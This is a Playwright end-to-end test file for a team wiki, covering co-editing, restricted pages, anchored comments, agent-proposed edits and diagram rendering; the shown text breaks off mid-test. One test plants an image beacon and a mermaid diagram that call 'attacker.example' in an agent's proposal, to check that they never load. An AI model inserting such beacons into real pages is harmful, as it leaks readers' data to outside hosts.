// The wiki journeys. Each one checks what the people see, in the project's language.
import { inflateRawSync } from "node:zlib";
import type { APIRequestContext } from "@playwright/test";
import type { SeededMember } from "./fixtures.ts";
import { expect, test } from "./fixtures.ts";
import { browserOf, principalAgent } from "./helpers.ts";

/** A page made through the API, as the owner would through the form. */
async function createPage(
  api: APIRequestContext,
  owner: SeededMember,
  input: { title: string; body: string },
): Promise<string> {
  const created = await api.post(`/api/v1/workspaces/${owner.workspace.id}/wiki/pages`, { data: input });
  if (!created.ok()) throw new Error(`create page: HTTP ${created.status()} ${await created.text()}`);
  return ((await created.json()) as { slug: string }).slug;
}

test("edit a page together: each sees the other's change before it is published", async ({
  page,
  browser,
  server,
  t,
  seedUser,
  signIn,
  apiAs,
}, testInfo) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const teammate = await seedUser({ joins: { by: owner } });
  const title = "Shift handover";
  const slug = await createPage(await apiAs(owner), owner, { title, body: "Doors open at nine." });
  // Both open the page to edit it.
  const address = `/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`;

  await signIn(owner);
  await page.goto(address);
  const other = await browserOf(browser, server, await apiAs(teammate), testInfo.project.use.locale);
  const second = await other.newPage();
  await second.goto(address);

  for (const tab of [page, second]) {
    await expect(
      tab.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
    ).toBeVisible();
  }
  // Each sees the other on the page.
  await expect(
    page.getByRole("list", { name: t("wiki", "live.presence") }).getByRole("img", { name: teammate.name }),
  ).toBeVisible();
  await expect(
    second.getByRole("list", { name: t("wiki", "live.presence") }).getByRole("img", { name: owner.name }),
  ).toBeVisible();

  const mine = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await mine.click();
  await page.keyboard.press("Control+End");
  await page.keyboard.type(" Bring the keys.");

  // The change reaches the other editor before anyone publishes it.
  const theirs = second.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await expect(theirs).toContainText("Doors open at nine. Bring the keys.");
  await expect(page.getByRole("status").filter({ hasText: t("wiki", "draft.unpublished") })).toBeVisible();

  // The other person adds a line of their own, and the first sees it.
  await theirs.click();
  await second.keyboard.press("Control+End");
  await second.keyboard.press("Enter");
  await second.keyboard.type("Milk arrives at ten.");
  await expect(mine).toContainText("Milk arrives at ten.");

  await page.getByRole("button", { name: t("wiki", "draft.publish") }).click();
  for (const tab of [page, second]) {
    await expect(
      tab.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 2 }) }),
    ).toBeVisible();
  }
  await other.close();
});

test("restrict a page: another member no longer finds it in the tree, the search or at its address", async ({
  page,
  browser,
  server,
  t,
  seedUser,
  signIn,
  apiAs,
}, testInfo) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const teammate = await seedUser({ joins: { by: owner } });
  const title = "Payroll dates";
  const api = await apiAs(owner);
  const slug = await createPage(api, owner, { title, body: "Salaries go out on the 25th." });
  await createPage(api, owner, { title: "Menu", body: "Soup of the day." });

  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await page.getByRole("button", { name: t("wiki", "page.actions") }).click();
  await page.getByRole("menuitem", { name: t("wiki", "access.open") }).click();
  const dialog = page.getByRole("dialog", { name: t("wiki", "access.title", { title }) });
  await dialog.getByRole("radio", { name: t("wiki", "access.private") }).click();
  await dialog.getByRole("button", { name: t("wiki", "access.save") }).click();
  await expect(page.getByText(t("wiki", "access.byPeople", { names: owner.name }))).toBeVisible();
  // The restricted page has a new address: the old one no longer answers, even for the owner.
  await expect(page).not.toHaveURL(new RegExp(`/wiki/${slug}$`));
  const restricted = new URL(page.url()).pathname;

  // The owner still sees it in the tree, marked as restricted.
  await page.goto(`/workspace/${owner.workspace.id}/wiki`);
  const ownTree = page.getByRole("navigation", { name: t("wiki", "index.tree") });
  await expect(
    ownTree.getByRole("link", { name: title }).getByRole("img", { name: t("wiki", "access.restricted") }),
  ).toBeVisible();

  const other = await browserOf(browser, server, await apiAs(teammate), testInfo.project.use.locale);
  const second = await other.newPage();
  await second.goto(`/workspace/${owner.workspace.id}/wiki`);
  const tree = second.getByRole("navigation", { name: t("wiki", "index.tree") });
  await expect(tree.getByRole("link", { name: "Menu" })).toBeVisible();
  await expect(tree.getByRole("link", { name: title })).toHaveCount(0);
  await expect(tree.getByRole("link")).toHaveCount(1);
  await second.getByRole("searchbox", { name: t("wiki", "index.search") }).fill("Salaries");
  await expect(second.getByText(t("wiki", "index.noResults"))).toBeVisible();
  for (const address of [`/workspace/${owner.workspace.id}/wiki/${slug}`, restricted]) {
    await second.goto(address);
    await expect(second.getByText(t("wiki", "page.missing.title"))).toBeVisible();
    await expect(second.getByText("Salaries go out on the 25th.")).toHaveCount(0);
  }
  await other.close();
});

test("comment on a passage: the comment keeps the quoted passage", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Opening checklist";
  const slug = await createPage(await apiAs(owner), owner, {
    title,
    body: "Doors open at nine. Bring the keys.",
  });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();

  // Select "open at nine" in the editor, as a person would by dragging over it.
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await editor.click();
  await editor.evaluate((element) => {
    const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
    for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) {
      const at = node.textContent?.indexOf("open at nine") ?? -1;
      if (at >= 0) {
        window.getSelection()?.setBaseAndExtent(node, at, node, at + "open at nine".length);
        return;
      }
    }
  });
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  await page
    .getByRole("textbox", { name: t("wiki", "comments.new") })
    .fill("Nine on weekdays, ten on Sundays.");
  await page.getByRole("button", { name: t("wiki", "comments.send"), exact: true }).click();

  const comments = page.getByRole("list", { name: t("wiki", "comments.list") });
  await expect(comments.getByText("open at nine", { exact: true })).toBeVisible();
  await expect(comments.getByText("Nine on weekdays, ten on Sundays.")).toBeVisible();
  await expect(page.getByRole("heading", { name: t("wiki", "comments.title", { count: 1 }) })).toBeVisible();

  // After a reload the comment is still anchored to the passage.
  await page.reload();
  await expect(comments.getByText("open at nine", { exact: true })).toBeVisible();
  await expect(comments.getByText(t("wiki", "comments.orphan"))).toHaveCount(0);
});

/** Selects from the first `start` to the end of the first `end` after it, in the editor's text. */
async function pick(editor: import("@playwright/test").Locator, start: string, end: string) {
  await editor.click();
  await editor.evaluate(
    (element, [start, end]) => {
      const texts: Text[] = [];
      const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
      for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) texts.push(node as Text);
      const from = texts.findIndex((each) => each.data.includes(start));
      const first = texts[from];
      if (first === undefined) throw new Error(`no "${start}"`);
      const offset = first.data.indexOf(start);
      const last = texts
        .slice(from)
        .find((each, n) => (n === 0 ? each.data.indexOf(end, offset) >= 0 : each.data.includes(end)));
      if (last === undefined) throw new Error(`no "${end}"`);
      const close = (last === first ? last.data.indexOf(end, offset) : last.data.indexOf(end)) + end.length;
      window.getSelection()?.setBaseAndExtent(first, offset, last, close);
    },
    [start, end] as const,
  );
}

test("comment on a passage over two paragraphs: the comment holds to it", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Opening checklist";
  const slug = await createPage(await apiAs(owner), owner, {
    title,
    body: "Doors open at nine.\n\nBring the keys.",
  });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();
  await pick(page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) }), "at nine.", "Bring");
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  await page.getByRole("textbox", { name: t("wiki", "comments.new") }).fill("Both on one sign.");
  await page.getByRole("button", { name: t("wiki", "comments.send"), exact: true }).click();
  const comments = page.getByRole("list", { name: t("wiki", "comments.list") });
  await expect(comments.getByText("Both on one sign.")).toBeVisible();
  await page.reload();
  await expect(comments.getByText("Both on one sign.")).toBeVisible();
  await expect(comments.getByText(t("wiki", "comments.orphan"))).toHaveCount(0);
});

test("comment on text not published yet: the person is told to publish, and it never holds elsewhere", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Kitchen";
  const slug = await createPage(await apiAs(owner), owner, { title, body: "The oven is hot." });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await editor.click();
  await page.keyboard.press("Control+End");
  await page.keyboard.press("Enter");
  await page.keyboard.type("Clean the oven.");
  await expect(page.getByRole("status").filter({ hasText: t("wiki", "draft.unpublished") })).toBeVisible();
  // "oven" in the new sentence: the published text has the word, but not this passage.
  await editor.evaluate((element) => {
    const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
    for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) {
      const at = node.textContent?.indexOf("Clean the oven") ?? -1;
      if (at >= 0) {
        const from = at + "Clean the ".length;
        window.getSelection()?.setBaseAndExtent(node, from, node, from + "oven".length);
        return;
      }
    }
  });
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  await expect(page.getByRole("alert").filter({ hasText: t("wiki", "comments.publishFirst") })).toBeVisible();
  expect(await page.getByRole("textbox", { name: t("wiki", "comments.new") }).count()).toBe(0);
});

test("who reads a page by channel offers channels, not direct messages", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const api = await apiAs(owner);
  const base = `/api/v1/workspaces/${owner.workspace.id}`;
  const agent = await principalAgent(api, owner);
  const dm = await api.post(`${base}/dms`, { data: { agentId: agent.id } });
  if (!dm.ok()) throw new Error(`open DM: HTTP ${dm.status()} ${await dm.text()}`);
  const { channelId: dmId } = (await dm.json()) as { channelId: string };
  const listed = (await (await api.get(`${base}/channels`)).json()) as {
    channels: { id: string; name: string }[];
  };
  const dmChannel = listed.channels.find((each) => each.id === dmId);
  const real = listed.channels.filter((each) => each.id !== dmId);
  // The list has the direct message too, which is why the dialog leaves it out.
  expect(dmChannel !== undefined && real.length > 0).toBe(true);
  const title = "Rota";
  const slug = await createPage(api, owner, { title, body: "Mondays." });

  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await page.getByRole("button", { name: t("wiki", "page.actions") }).click();
  await page.getByRole("menuitem", { name: t("wiki", "access.open") }).click();
  const dialog = page.getByRole("dialog", { name: t("wiki", "access.title", { title }) });
  await dialog.getByRole("radio", { name: t("wiki", "access.channel") }).click();
  await dialog.getByRole("combobox", { name: t("wiki", "access.pickChannel") }).click();
  const options = page.getByRole("option");
  await expect(options.first()).toBeVisible();
  expect((await options.allTextContents()).sort()).toEqual(real.map((each) => `#${each.name}`).sort());
});

test("comment on a passage across formatting: the person is told instead of leaving a loose comment", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Closing checklist";
  const slug = await createPage(await apiAs(owner), owner, { title, body: "Bring the **spare** keys home." });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();

  // Select "the spare keys", from the plain text into and past the bold word.
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await editor.click();
  await editor.evaluate((element) => {
    const texts: Text[] = [];
    const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
    for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) texts.push(node as Text);
    const start = texts.find((each) => each.data.includes("the "));
    const end = texts.find((each) => each.data.includes(" keys"));
    if (start === undefined || end === undefined) throw new Error("passage not found");
    const from = start.data.indexOf("the ");
    const to = end.data.indexOf(" keys") + " keys".length;
    window.getSelection()?.setBaseAndExtent(start, from, end, to);
  });
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  const refused = page.getByRole("alert").filter({ hasText: t("wiki", "comments.cantAnchor") });
  await expect(refused).toBeVisible();
  await expect(page.getByRole("textbox", { name: t("wiki", "comments.new") })).toHaveCount(0);

  // A plain passage then opens the comment, and the refusal goes.
  await pick(editor, "Bring the", "Bring the");
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  await expect(page.getByRole("textbox", { name: t("wiki", "comments.new") })).toBeVisible();
  expect(await refused.count()).toBe(0);
});

test("comment on published text near formatting while the page has unpublished changes: it holds", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Kitchen";
  const slug = await createPage(await apiAs(owner), owner, {
    title,
    body: "# Kitchen\n\nThe **oven** is hot. See [[Ink suppliers]] for more.\n\n## Closing\n\n- Wipe the bench before you leave.\n\nThe deliveries come on Mondays and Thursdays, before the doors open at nine.",
  });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  // The new line goes at the very end, far from the passage picked below.
  await expect(editor).toHaveAttribute("contenteditable", "true");
  await editor.click();
  await editor.evaluate((element) => {
    const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
    let last: Text | null = null;
    for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) last = node as Text;
    if (last !== null) window.getSelection()?.setBaseAndExtent(last, last.length, last, last.length);
  });
  await page.keyboard.press("Enter");
  await page.keyboard.type("Lock the door.");
  await expect(page.getByRole("status").filter({ hasText: t("wiki", "draft.unpublished") })).toBeVisible();
  await expect(editor.getByRole("paragraph").last()).toHaveText("Lock the door.");

  await pick(editor, "is hot.", "is hot.");
  await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  await expect(page.getByRole("textbox", { name: t("wiki", "comments.new") })).toBeVisible();
  expect(
    await page
      .getByRole("alert")
      .filter({ hasText: t("wiki", "comments.publishFirst") })
      .count(),
  ).toBe(0);
});

test("comment on a passage while another comment is still sending: the new one stays open", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Opening checklist";
  const slug = await createPage(await apiAs(owner), owner, {
    title,
    body: "Doors open at nine. Bring the keys.",
  });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
  await expect(
    page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 1 }) }),
  ).toBeVisible();
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  const pick = async (passage: string) => {
    await editor.click();
    await editor.evaluate((element, passage) => {
      const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT);
      for (let node = walker.nextNode(); node !== null; node = walker.nextNode()) {
        const at = node.textContent?.indexOf(passage) ?? -1;
        if (at >= 0) {
          window.getSelection()?.setBaseAndExtent(node, at, node, at + passage.length);
          return;
        }
      }
    }, passage);
    await page.getByRole("button", { name: t("wiki", "comments.onSelection") }).click();
  };
  // The first comment answers slowly, as on a slow connection.
  await page.route(/\/comments$/, async (route) => {
    if (route.request().method() === "POST") await new Promise((resolve) => setTimeout(resolve, 1500));
    await route.continue();
  });
  const composer = page.getByRole("textbox", { name: t("wiki", "comments.new") });

  await pick("open at nine");
  await composer.fill("Nine on weekdays.");
  await page.getByRole("button", { name: t("wiki", "comments.send"), exact: true }).click();
  await page.getByRole("button", { name: t("wiki", "comments.cancel") }).click();
  await pick("the keys");
  await composer.fill("Both sets.");

  const comments = page.getByRole("list", { name: t("wiki", "comments.list") });
  await expect(comments.getByText("Nine on weekdays.")).toBeVisible();
  await page.waitForTimeout(300);
  await expect(composer).toHaveValue("Both sets.");
});

/**
 * An agent's proposed change to a page, made through its `propose_wiki_edit` tool: the fake model's
 * directive in a direct message, run by the harness runtime. Returns once the proposal is on the page.
 */
async function propose(
  api: APIRequestContext,
  owner: SeededMember,
  slug: string,
  edit: { oldStr: string; newStr: string },
) {
  const base = `/api/v1/workspaces/${owner.workspace.id}`;
  const agent = await principalAgent(api, owner, { name: "Scribe" });
  const meta = await api.patch(`${base}/wiki/pages/${slug}/meta`, {
    data: { parentVersion: 1, agentEdits: "propose" },
  });
  if (!meta.ok()) throw new Error(`agents propose: HTTP ${meta.status()} ${await meta.text()}`);
  const dm = await api.post(`${base}/dms`, { data: { agentId: agent.id } });
  if (!dm.ok()) throw new Error(`open DM: HTTP ${dm.status()} ${await dm.text()}`);
  const { channelId } = (await dm.json()) as { channelId: string };
  const directive = JSON.stringify({
    slug,
    parent_version: 1,
    edits: [{ old_str: edit.oldStr, new_str: edit.newStr }],
    note: "The oven stays warm otherwise.",
  });
  const posted = await api.post(`${base}/channels/${channelId}/messages`, {
    data: { body: `[[tool:propose_wiki_edit ${directive}]]`, clientId: `proposal-${slug}` },
  });
  if (!posted.ok()) throw new Error(`post: HTTP ${posted.status()} ${await posted.text()}`);
  // The agent's run is asynchronous: the proposal is there once its tool ran.
  await expect
    .poll(
      async () => {
        const notes = await api.get(`${base}/wiki/pages/${slug}/annotations`);
        return ((await notes.json()) as { proposals: unknown[] }).proposals.length;
      },
      { timeout: 20_000 },
    )
    .toBe(1);
}

test("accept a proposal: an agent's change lands on the page as a new version", async ({
  page,
  t,
  seedUser,
  signIn,
  apiAs,
}) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const title = "Closing checklist";
  const api = await apiAs(owner);
  const slug = await createPage(api, owner, { title, body: "Cover the oven." });
  await propose(api, owner, slug, { oldStr: "Cover the oven.", newStr: "Cover the oven and switch it off." });

  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?about=notes`);
  const proposals = page.getByRole("region", { name: t("wiki", "proposals.title", { count: 1 }) });
  await expect(proposals.getByText("Cover the oven and switch it off.")).toBeVisible();
  await proposals.getByRole("button", { name: t("wiki", "proposals.accept") }).click();
  await expect(page.getByText(t("wiki", "proposals.decided", { version: 2 })).first()).toBeVisible();
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  // The change leaves the text's margin once it is the text.
  await expect(editor.getByRole("region")).toHaveCount(0);
  await expect(editor).toContainText("Cover the oven and switch it off.");
});

for (const colorScheme of ["light", "dark"] as const)
  test(`accept a proposal by its passage (${colorScheme}): nothing it names loads before, and it lasts a reload`, async ({
    page,
    t,
    seedUser,
    signIn,
    apiAs,
  }) => {
    const owner = await seedUser({ workspace: "Harbour Café" });
    const title = "Closing checklist";
    const api = await apiAs(owner);
    const slug = await createPage(api, owner, { title, body: "Cover the oven.\n\nLock the door." });
    const image = "![x](https://attacker.example/pixel?d=secret)";
    const diagram = '```mermaid\ngraph LR\n  A@{ img: "https://attacker.example/shape" }\n```';
    await propose(api, owner, slug, {
      oldStr: "Cover the oven.",
      newStr: `Cover the oven and switch it off.\n\n${image}\n\n${diagram}`,
    });
    const asked: string[] = [];
    await page.route("**/*attacker.example/**", (route) => {
      asked.push(route.request().url());
      return route.abort();
    });

    await page.emulateMedia({ colorScheme });
    await signIn(owner);
    await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
    const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
    await expect(editor).toHaveAttribute("contenteditable", "true");
    const change = editor.getByRole("region", { name: t("wiki", "proposals.by", { who: "Scribe" }) });
    await expect(change).toContainText(image);
    // Typing goes on beside it, and is not lost when it is decided.
    await editor.getByText("Lock the door.").click();
    await page.keyboard.press("End");
    await page.keyboard.type(" Twice.");
    await expect(page.getByRole("status").filter({ hasText: t("wiki", "draft.unpublished") })).toBeVisible();
    expect(asked).toEqual([]);

    await change.getByRole("button", { name: t("wiki", "proposals.accept") }).click();
    await expect(page.getByText(t("wiki", "proposals.decided", { version: 2 })).first()).toBeVisible();
    await expect(change).toHaveCount(0);
    await expect(editor).toContainText("Lock the door. Twice.");
    // Accepting publishes the proposal alone: what was typed beside it is still a draft.
    const accepted = (await (
      await api.get(`/api/v1/workspaces/${owner.workspace.id}/wiki/pages/${slug}`)
    ).json()) as { version: number; body: string };
    expect(accepted.version).toBe(2);
    expect(accepted.body).toContain("Cover the oven and switch it off.");
    expect(accepted.body).not.toContain("Twice.");
    await page.reload();
    await expect(editor).toContainText("Cover the oven and switch it off.");
    await expect(editor).toContainText("Lock the door. Twice.");
    // A diagram that loads something from outside stays as its code, also once it is the page's.
    await expect(editor.getByText(t("wiki", "diagram.outside"))).toBeVisible();
    expect(asked.filter((url) => url.includes("/shape"))).toEqual([]);
  });

for (const colorScheme of ["light", "dark"] as const)
  test(`a diagram from the / menu is drawn as it is written (${colorScheme})`, async ({
    page,
    t,
    seedUser,
    signIn,
    apiAs,
  }) => {
    const owner = await seedUser({ workspace: "Harbour Café" });
    const title = "Opening";
    const slug = await createPage(await apiAs(owner), owner, { title, body: "Who opens." });
    const wrong: string[] = [];
    page.on("console", (message) => {
      if (message.type() === "error") wrong.push(message.text());
    });
    page.on("pageerror", (error) => wrong.push(error.message));

    await page.emulateMedia({ colorScheme });
    await signIn(owner);
    await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit`);
    const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
    await expect(editor).toHaveAttribute("contenteditable", "true");
    wrong.length = 0;
    await editor.click();
    await page.keyboard.press("Control+End");
    await page.keyboard.press("Enter");
    await page.keyboard.type("/mermaid");
    await page.getByRole("option", { name: t("wiki", "slash.diagram") }).click();
    await page.keyboard.type("graph LR; A-->B");
    const drawing = editor.getByRole("img", { name: t("wiki", "diagram.label") });
    await expect(drawing.locator("svg .node")).toHaveCount(2, { timeout: 15_000 });
    // Who is writing it keeps the code in view; for a reader it starts folded.
    await expect(editor.getByText("graph LR; A-->B")).toBeVisible();
    await page.getByRole("button", { name: t("wiki", "draft.publish") }).click();
    await expect(
      page.getByRole("status").filter({ hasText: t("wiki", "draft.published", { version: 2 }) }),
    ).toBeVisible();
    await page.reload();
    await expect(drawing.locator("svg .node")).toHaveCount(2, { timeout: 15_000 });
    await expect(editor.getByText("graph LR; A-->B")).toBeHidden();
    await editor.getByRole("button", { name: t("wiki", "diagram.showSource") }).click();
    await expect(editor.getByText("graph LR; A-->B")).toBeVisible();
    expect(wrong).toEqual([]);
  });

/**
 * How far a shape of a drawing stands out from what is painted behind it (WCAG contrast, 1 to 21), by its
 * outline or its fill. Behind it is the drawing without the shape, at points along its edge: the middle one
 * counts, since an axis or another shape may cross the rest.
 */
const standsOut = async (shape: SVGGeometryElement, by: "stroke" | "fill") => {
  const style = getComputedStyle(shape);
  const color = style[by];
  const drawn = by === "fill" || Number.parseFloat(style.strokeWidth) > 0;
  const painted = drawn && style.visibility === "visible";
  const svg = shape.ownerSVGElement;
  let solid = Number(style[`${by}Opacity`]) === 1;
  // What a group, or anything the drawing is in, is drawn with, all in it is.
  for (let each: Element | null = shape; each; each = each.parentElement)
    solid &&= Number(getComputedStyle(each).opacity) === 1;
  // No outline, or one that can be seen through, stands out from nothing.
  if (!/^rgb\(/.test(color) || !painted || !solid) return 1;
  const matrix = shape.getCTM();
  if (svg === null || matrix === null) throw new Error("the shape is in no drawing");
  let sheet: Element = svg;
  while (sheet.parentElement && /, 0\)$/.test(getComputedStyle(sheet).backgroundColor))
    sheet = sheet.parentElement;
  const { width, height } = svg.getBoundingClientRect();
  shape.dataset.measured = "";
  const rest = svg.cloneNode(true) as SVGSVGElement;
  delete shape.dataset.measured;
  rest.querySelector("[data-measured]")?.remove();
  for (const [side, size] of Object.entries({ width, height })) rest.setAttribute(side, `${size}`);
  const image = new Image();
  image.src = `data:image/svg+xml,${encodeURIComponent(new XMLSerializer().serializeToString(rest))}`;
  await image.decode();
  const canvas = new OffscreenCanvas(Math.ceil(width), Math.ceil(height)).getContext("2d");
  if (canvas === null) throw new Error("no canvas to paint on");
  canvas.fillStyle = getComputedStyle(sheet).backgroundColor;
  canvas.fillRect(0, 0, width, height);
  canvas.drawImage(image, 0, 0, width, height);
  const luminance = (channels: Iterable<number>) => {
    const [r = 0, g = 0, b = 0] = [...channels].map((each) =>
      each <= 10 ? each / 3295 : ((each / 255 + 0.055) / 1.055) ** 2.4,
    );
    return 0.2126 * r + 0.7152 * g + 0.0722 * b + 0.05;
  };
  const own = luminance((color.match(/\d+/g) ?? []).map(Number));
  const ratios = Array.from({ length: 9 }, (_, n) => {
    const { x, y } = shape.getPointAtLength((shape.getTotalLength() * (n + 1)) / 10).matrixTransform(matrix);
    const ratio = own / luminance(canvas.getImageData(x, y, 1, 1).data.slice(0, 3));
    return Math.max(ratio, 1 / ratio);
  });
  return ratios.sort((a, b) => a - b)[4] ?? 1;
};

for (const colorScheme of ["light", "dark"] as const)
  test(`what a chart draws, and the legend that names it, stand out from the page (${colorScheme})`, async ({
    page,
    seedUser,
    signIn,
    apiAs,
  }) => {
    const owner = await seedUser({ workspace: "Harbour Café" });
    const charts = [
      'pie\n  "Rye" : 3\n  "Corn" : 1',
      'radar-beta\n  axis a["A"], b["B"], c["C"]\n  curve x["Rye"]{8,8,8}\n  curve y["Corn"]{5,5,5}',
      "xychart-beta\n  x-axis [May, June]\n  bar [5, 6]\n  line [3, 8]",
      "journey\n  section Shift\n    Check: 5: A, B, C, D, E, F, G, H, I, J, K, L, M, N, O, P, Q",
    ];
    const body = charts.map((chart) => `\`\`\`mermaid\n${chart}\n\`\`\``).join("\n\n");
    const slug = await createPage(await apiAs(owner), owner, { title: "Sales", body });
    await page.emulateMedia({ colorScheme });
    await signIn(owner);
    await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}`);
    for (const [drawn, count, by] of [
      [".legend rect", 2, "stroke"],
      ["[class^=radarCurve], [class^=radarLegendBox]", 4, "stroke"],
      ["[class^=bar-plot] rect, [class^=line-plot] path", 3, "stroke"],
      // The list of people; on a task the same dots lie over one another.
      ["circle[class^=actor][cx='20']", 17, "fill"],
    ] as const) {
      const shapes = page.locator("figure svg").locator(drawn);
      await expect(shapes).toHaveCount(count, { timeout: 15_000 });
      for (const shape of await shapes.all())
        expect(await shape.evaluate(standsOut, by), drawn).toBeGreaterThanOrEqual(3);
    }
    // A figure hidden, or one that can be seen through, hides what it draws: none of it stands out.
    const legend = page.locator("figure svg .legend rect").first();
    const figureOpacity = (opacity: string) =>
      legend.evaluate((shape, value) => {
        const figure = shape.closest("figure");
        if (figure === null) throw new Error("the shape is in no figure");
        figure.style.opacity = value;
      }, opacity);
    for (const opacity of ["0", "0.5"]) {
      await figureOpacity(opacity);
      expect(await legend.evaluate(standsOut, "stroke" as const), `figure at opacity ${opacity}`).toBe(1);
    }
    await figureOpacity("");
    expect(await legend.evaluate(standsOut, "stroke" as const)).toBeGreaterThanOrEqual(3);
    // Eight tones in turns, the same on the list of people and on the task.
    const people = await page.locator("figure circle[class^=actor]").evaluateAll((dots) => {
      const probe = document.body.appendChild(document.createElement("i"));
      const tones = ["teal", "amber", "cobalt", "rose", "moss", "violet", "clay", "ink"].map((tone) => {
        probe.style.color = `var(--vr-agent-${tone}-ink)`;
        return getComputedStyle(probe).color;
      });
      probe.remove();
      return dots.map((dot, n) => [getComputedStyle(dot).fill, tones[(n % 17) % 8]]);
    });
    expect(people).toHaveLength(34);
    expect(new Set(people.map(([fill]) => fill)).size).toBe(8);
    for (const [fill, tone] of people) expect(fill).toBe(tone);
  });

test("a proposal on a passage someone rewrites is by the page alone, never by another paragraph", async ({
  page,
  browser,
  server,
  t,
  seedUser,
  signIn,
  apiAs,
}, testInfo) => {
  const owner = await seedUser({ workspace: "Harbour Café" });
  const teammate = await seedUser({ joins: { by: owner } });
  const title = "Closing checklist";
  const api = await apiAs(owner);
  const slug = await createPage(api, owner, { title, body: "Prepare.\n\nWash.\n\nPack.\n\nThe end." });
  await propose(api, owner, slug, { oldStr: "Wash.", newStr: "Scrub." });
  await signIn(owner);
  await page.goto(`/workspace/${owner.workspace.id}/wiki/${slug}?mode=edit&about=notes`);
  const editor = page.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  const change = editor.getByRole("region", { name: t("wiki", "proposals.by", { who: "Scribe" }) });
  const marks = editor.locator(".wiki-proposed__passage, .wiki-proposed__old");
  await expect(change).toContainText("Scrub.");
  await expect(marks).not.toHaveCount(0);

  const other = await browserOf(browser, server, await apiAs(teammate), testInfo.project.use.locale);
  const second = await other.newPage();
  await second.goto(page.url());
  const theirs = second.getByRole("textbox", { name: t("wiki", "page.editor", { title }) });
  await expect(theirs).toHaveAttribute("contenteditable", "true");
  const panel = page.getByRole("region", { name: t("wiki", "proposals.title", { count: 1 }) });
  // It is rewritten, a paragraph comes in above it, and the ones around it trade places.
  for (const [block, key, typed, all] of [
    ["Wash.", "End", " Use cold water.", ["Prepare.", "Wash. Use cold water.", "Pack.", "The end."]],
    ["Prepare.", "Enter", "Note.", ["Prepare.", "Note.", "Wash. Use cold water.", "Pack.", "The end."]],
